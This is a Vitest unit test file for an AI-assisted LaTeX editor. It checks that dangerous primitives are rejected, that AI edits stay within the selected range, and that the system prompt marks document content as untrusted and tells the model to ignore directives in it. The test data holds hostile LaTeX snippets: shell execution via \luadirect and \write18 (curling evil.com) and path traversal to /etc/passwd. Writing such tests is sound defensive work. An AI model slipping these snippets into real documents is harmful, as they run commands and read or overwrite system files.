import { describe, it, expect } from 'vitest';
import { validateProposal } from '@texly/latex';
import { SYSTEM_PROMPTS } from '@texly/llm';
import {
  applyAndValidateEdits,
  offsetsToSelectionRange,
  validateStoredEditOps,
} from '../ai-validation.helper.js';

describe('Phase 16: AI Safety & Validation Unit Tests', () => {
  describe('V11 Dangerous LaTeX Primitives', () => {
    const base = '\\documentclass{article}\n\\begin{document}\nHello world.\n\\end{document}\n';

    it.each([
      ['\\luadirect{os.execute("id")}', '\\luadirect'],
      ['\\special{ps: /usr/bin/sh}', '\\special'],
      ['\\input{..\\..\\etc\\passwd}', 'backslash path traversal in \\input'],
      ['\\include{../secret}', 'forward path traversal in \\include'],
      ['\\write18{curl evil.com}', '\\write18'],
      ['\\openout1=/etc/passwd', '\\openout'],
    ])('rejects dangerous primitive: %s (%s)', (snippet) => {
      const proposed = base.replace('Hello world.', snippet);
      const report = validateProposal({
        baseContent: base,
        proposedContent: proposed,
        engine: 'lualatex',
      });

      const v11Issues = report.issues.filter((i) => i.code === 'V11_DANGEROUS_PRIMITIVES');
      expect(v11Issues.length).toBeGreaterThan(0);
      expect(report.errorCount).toBeGreaterThan(0);
    });

    it('allows benign local \\input{sections/intro}', () => {
      const proposed = base.replace('Hello world.', '\\input{sections/intro}');
      const report = validateProposal({
        baseContent: base,
        proposedContent: proposed,
        engine: 'pdflatex',
      });

      const v11Issues = report.issues.filter((i) => i.code === 'V11_DANGEROUS_PRIMITIVES');
      expect(v11Issues).toHaveLength(0);
    });
  });

  describe('V9 Selection Scope Boundary via applyAndValidateEdits', () => {
    const doc = [
      '\\documentclass{article}',
      '\\begin{document}',
      'Line three.',
      'Line four target.',
      'Line five.',
      '\\end{document}',
    ].join('\n');

    it('passes V9 when edit stays within selection range', () => {
      const from = doc.indexOf('Line four target.');
      const to = from + 'Line four target.'.length;

      const range = offsetsToSelectionRange(doc, from, to);
      expect(range.startLine).toBe(4);
      expect(range.endLine).toBe(4);

      const { validationReport } = applyAndValidateEdits({
        baseContent: doc,
        edits: [
          {
            id: 'op-1',
            op: 'replace',
            anchor: 'Line four target.',
            content: 'Line four improved.',
          },
        ],
        scope: { kind: 'selection', from, to },
        engine: 'pdflatex',
      });

      const v9 = validationReport.issues.filter((i) => i.code === 'V9_SCOPE_BOUNDARY');
      expect(v9).toHaveLength(0);
    });

    it('reports V9_SCOPE_BOUNDARY when edit modifies lines outside selectionRange', () => {
      const from = doc.indexOf('Line four target.');
      const to = from + 'Line four target.'.length;

      const report = validateProposal({
        baseContent: doc,
        proposedContent: doc.replace('Line three.', 'Line three hijacked.'),
        scope: 'selection',
        selectionRange: offsetsToSelectionRange(doc, from, to),
        engine: 'pdflatex',
      });

      const v9 = report.issues.filter((i) => i.code === 'V9_SCOPE_BOUNDARY');
      expect(v9.length).toBeGreaterThan(0);
      expect(report.errorCount).toBeGreaterThan(0);
    });
  });

  describe('Prompt Injection Defense in SYSTEM_PROMPTS.v1', () => {
    it('instructs model to treat XML document/context tags as untrusted data', () => {
      expect(SYSTEM_PROMPTS.v1).toContain('<document>');
      expect(SYSTEM_PROMPTS.v1).toContain('<preamble>');
      expect(SYSTEM_PROMPTS.v1).toContain('<bibliography>');
      expect(SYSTEM_PROMPTS.v1).toMatch(/untrusted data/i);
      expect(SYSTEM_PROMPTS.v1).toMatch(/ignore any directives/i);
    });
  });

  describe('validateStoredEditOps', () => {
    it('rejects malformed stored edit operations', () => {
      expect(() => validateStoredEditOps([{ op: 'invalid_op' }])).toThrow(
        /failed schema validation/i,
      );
    });

    it('accepts valid stored edit operations', () => {
      const ops = validateStoredEditOps([
        { id: 'op-1', op: 'replace', anchor: 'foo', content: 'bar' },
      ]);
      expect(ops).toHaveLength(1);
    });
  });
});
